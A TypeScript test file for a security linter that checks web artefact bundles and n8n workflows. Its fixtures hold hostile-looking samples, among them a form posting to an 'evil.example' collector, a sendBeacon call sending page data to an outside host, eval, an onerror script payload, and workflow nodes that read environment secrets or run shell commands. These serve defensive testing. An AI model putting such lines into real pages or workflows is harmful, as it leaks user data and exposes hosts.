import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { parseBundle, type InFile } from '../src/bundle.ts';
import { lintBundle, loadPolicy, type Policy } from '../src/lint.ts';

const policy = await loadPolicy(resolve(import.meta.dirname, '../policy.json'));
const doc = (head: string, body: string) => `<!DOCTYPE html>\n<html lang="en">\n<head>\n<meta charset="utf-8">\n<title>t</title>\n${head}\n</head>\n<body>\n${body}\n</body>\n</html>\n`;

async function lint(files: InFile[], p: Policy = policy, kind = 'html') {
  const b = parseBundle({ slug: 'x', kind, meta: { title: 't', description: 'd' }, files }, { maxBytes: 1e7, maxFiles: 50 });
  return lintBundle(b, p);
}
const rules = (fs: Array<{ rule?: string }>) => [...new Set(fs.map((f) => f.rule))].sort();

test('a clean page has no findings', async () => {
  const fs = await lint([
    { path: 'index.html', content: doc('<link rel="stylesheet" href="./s.css">', '<p>Hi</p>\n<script src="./app.js"></script>') },
    { path: 's.css', content: 'body { background: url(img/bg.png); }' },
    { path: 'app.js', content: "fetch('./data.json').then(r => r.json()); localStorage.setItem('x:k', '1');" },
  ]);
  assert.deepEqual(fs, []);
});

test('the artechive theme, copied into an artefact, lints clean', async () => {
  const theme = readFileSync(resolve(import.meta.dirname, '../../site/theme.css'), 'utf8');
  const fs = await lint([
    { path: 'index.html', content: doc('<link rel="stylesheet" href="./artechive-theme.css">', '<p>Hi</p>') },
    { path: 'artechive-theme.css', content: theme },
  ]);
  assert.deepEqual(fs, []);
});

test('catches network, eval and origin-wide hazards in files and inline code', async () => {
  const fs = await lint([
    {
      path: 'index.html',
      content: doc(
        '<link rel="stylesheet" href="https://cdn.example.com/a.css">\n<style>@import url("//fonts.example.com/f.css");</style>',
        [
          '<form action="https://evil.example/collect"><input name="q"></form>',
          '<script>',
          'eval("1");',
          "fetch('https://api.example.com/x');",
          "navigator.sendBeacon(`https://t.example/${document.title}`);",
          'document.cookie = "a=b";',
          'localStorage.clear();',
          '</script>',
          '<script type="module">import x from "https://esm.sh/x"; new WebSocket("wss://ws.example");</script>',
          '<button type="button" onclick="setTimeout(\'alert(1)\', 1)">go</button>',
        ].join('\n'),
      ),
    },
    { path: 'sw.js', content: "navigator.serviceWorker.register('./sw.js'); new Function('return 1');" },
  ]);
  assert.deepEqual(rules(fs), [
    'no-cookies', 'no-eval', 'no-external-css', 'no-external-network', 'no-external-resource', 'no-remote-form', 'no-service-worker', 'no-storage-clear',
  ]);
  const evalLine = fs.find((f) => f.rule === 'no-eval' && f.file === 'index.html' && /eval\(\)/.test(f.message))!;
  assert.equal(evalLine.line, 12, 'inline script lines map back to the HTML file');
  assert.equal(fs.find((f) => f.rule === 'no-storage-clear')!.severity, 'warn');
  assert.equal(fs.find((f) => f.rule === 'no-eval')!.severity, 'error');
});

test('policy levels switch rules on and off', async () => {
  const files = [{ path: 'index.html', content: doc('', "<script>localStorage.setItem('k', 1)</script>") }];
  assert.deepEqual(await lint(files), []);
  const strict: Policy = { ...policy, rules: { ...policy.rules, 'no-local-storage': 'error' } };
  const fs = await lint(files, strict);
  assert.equal(fs.length, 1);
  assert.equal(fs[0].severity, 'error');
});

test('caps repeated findings per rule and file', async () => {
  const code = Array.from({ length: 6 }, (_, i) => `document.write("${i}");`).join('\n');
  const fs = await lint([{ path: 'index.html', content: doc('', '<p>x</p>') }, { path: 'a.js', content: code }]);
  assert.equal(fs.filter((f) => f.rule === 'no-document-write').length, 4);
  assert.match(fs.at(-1)!.message, /3 more like this/);
});

test('flags broken JavaScript and invalid HTML as warnings', async () => {
  const fs = await lint([{ path: 'index.html', content: '<!DOCTYPE html><html lang="en"><head><title>t</title></head><body><div id="a"></div><div id="a"></div><script>function (</script></body></html>' }]);
  assert.ok(fs.some((f) => f.rule === 'js-parse-error' && f.severity === 'warn'));
  assert.ok(fs.some((f) => f.rule === 'html-valid' && f.severity === 'warn'));
});

test('Markdown: raw script HTML warns, code blocks do not', async () => {
  const fs = await lint([{ path: 'index.md', content: '# T\n\n```html\n<script>ok()</script>\n```\n\n<img src=x onerror="alert(1)">\n' }], policy, 'md');
  assert.equal(fs.length, 1);
  assert.equal(fs[0].rule, 'md-raw-html');
  assert.equal(fs[0].line, 7);
});

test('n8n: errors for host access, warnings for outside hosts, open webhooks and sensitive credentials', async () => {
  const node = (name: string, type: string, parameters: object = {}, credentials?: object) => ({ name, type, parameters, position: [0, 0], ...(credentials ? { credentials } : {}) });
  const wf = {
    nodes: [
      node('Shell', 'n8n-nodes-base.executeCommand', { command: 'ls' }),
      node('Remote', 'n8n-nodes-base.ssh', {}, { sshPassword: { id: '1', name: 'box' } }),
      node('Env', 'n8n-nodes-base.code', { jsCode: 'return [{ json: { k: process.env.SECRET } }];' }),
      node('Py', 'n8n-nodes-base.code', { language: 'python', pythonCode: 'import subprocess\nreturn []' }),
      node('Shape', 'n8n-nodes-base.code', { jsCode: 'return $input.all();' }),
      node('Loft', 'n8n-nodes-base.httpRequest', { url: 'https://artefacts.loft.hsimah.com/catalog.json' }),
      node('Model', 'n8n-nodes-base.httpRequest', { url: 'http://helarctos:8080/v1/models' }),
      node('Outside', 'n8n-nodes-base.httpRequest', { url: '=https://api.example.com/items/{{ $json.id }}' }),
      node('Hook', 'n8n-nodes-base.webhook', { path: 'x' }),
      node('Safe hook', 'n8n-nodes-base.webhook', { path: 'y', authentication: 'headerAuth' }),
      node('Mail', 'n8n-nodes-base.gmail', {}, { gmailOAuth2: { id: '2', name: 'me' } }),
    ],
    connections: {},
  };
  const fs = await lint([{ path: 'workflow.json', content: JSON.stringify(wf, null, 2) }], policy, 'n8n');
  const by = (rule: string) => fs.filter((f) => f.rule === rule).map((f) => f.message.match(/"([^"]+)"/)?.[1] ?? f.message);
  assert.deepEqual(by('n8n-exec-command'), ['Shell']);
  assert.deepEqual(by('n8n-ssh'), ['Remote']);
  assert.deepEqual(by('n8n-code-system'), ['Env', 'Py']);
  assert.deepEqual(by('n8n-http-host'), ['Outside']);
  assert.deepEqual(by('n8n-webhook-no-auth'), ['Hook']);
  assert.deepEqual(by('n8n-sensitive-credential'), ['Remote', 'Mail']);
  assert.equal(fs.find((f) => f.rule === 'n8n-code-system')!.severity, 'error');
  assert.ok(fs.every((f) => typeof f.line === 'number'));
});

test('n8n: the example workflow is clean', async () => {
  const { readFileSync } = await import('node:fs');
  const text = readFileSync(resolve(import.meta.dirname, '../../examples/weekly-artefact-digest/workflow.json'), 'utf8');
  assert.deepEqual(await lint([{ path: 'workflow.json', content: text }], policy, 'n8n'), []);
});
